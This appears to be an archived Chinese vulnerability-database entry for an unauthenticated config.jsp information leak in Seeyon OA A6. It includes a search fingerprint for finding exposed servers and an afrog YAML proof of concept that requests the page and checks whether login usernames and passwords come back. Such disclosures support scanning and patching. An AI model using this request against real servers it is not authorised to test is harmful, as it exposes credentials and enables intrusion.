---
title: 'seeyon-a6-config-disclosure: 致远OA A6 config.jsp 敏感信息泄漏漏洞'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: 致远OA A6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-a6-config-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/Lf6TPNFHF1dnWK6zwzdPbz5momxiqBQRhOUVeRMuK9I53akVt_LaauJ7lPrSMkNEt6lA2lPPcJDyWYnYKxvyo-qD5SlWnt2bA8kGaINB8_ILSDAnmkXK8SmldwlZoui4
references:
- https://www.ddpoc.com/DVB-2023-4666.html
- https://www.hackjie.com/docs/3304.html
- https://cn-sec.com/archives/1461819.html
- https://blog.csdn.net/weixin_53009585/article/details/129688697
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://developer.baidu.com/article/details/3162588
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-A6-initDataAssess.jsp-%E7%94%A8%E6%88%B7%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A6%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%EF%BC%88%E4%B8%80%EF%BC%89/
---

# seeyon-a6-config-disclosure: 致远OA A6 config.jsp 敏感信息泄漏漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Lf6TPNFHF1dnWK6zwzdPbz5momxiqBQRhOUVeRMuK9I53akVt_LaauJ7lPrSMkNEt6lA2lPPcJDyWYnYKxvyo-qD5SlWnt2bA8kGaINB8_ILSDAnmkXK8SmldwlZoui4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：致远OA A6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

致远OA A6 config.jsp页面可未授权访问，导致敏感信息泄漏漏洞，攻击者通过漏洞可以获取服务器中的敏感信息body="yyoa" && app="致远互联-OA"

## PoC

```yaml
id: seeyon-a6-config-disclosure

info:
  name: 致远OA A6 config.jsp 敏感信息泄漏漏洞
  author: zan8in
  severity: high
  description: |
    致远OA A6 config.jsp页面可未授权访问，导致敏感信息泄漏漏洞，攻击者通过漏洞可以获取服务器中的敏感信息
    body="yyoa" && app="致远互联-OA"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A6%20config.jsp%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html
rules:
  r0:
    request:
      method: GET
      path: /yyoa/ext/trafaxserver/SystemManage/config.jsp
    expression: response.status == 200 && response.body.bcontains(b'本地区号')&& response.body.bcontains(b'IP地址')&& response.body.bcontains(b'登录用户名') && response.body.bcontains(b'登录密码')
expression: r0()
```

独立文件：[`pocs/2025/2025_seeyon-a6-config-disclosure-致远oa-a6-config-jsp-敏感信息泄漏漏洞.yaml`](../../pocs/2025/2025_seeyon-a6-config-disclosure-致远oa-a6-config-jsp-敏感信息泄漏漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-a6-config-disclosure.yaml
- https://www.ddpoc.com/DVB-2023-4666.html
- https://www.hackjie.com/docs/3304.html
- https://cn-sec.com/archives/1461819.html
- https://blog.csdn.net/weixin_53009585/article/details/129688697
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://developer.baidu.com/article/details/3162588
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-A6-initDataAssess.jsp-%E7%94%A8%E6%88%B7%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A6%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%EF%BC%88%E4%B8%80%EF%BC%89/
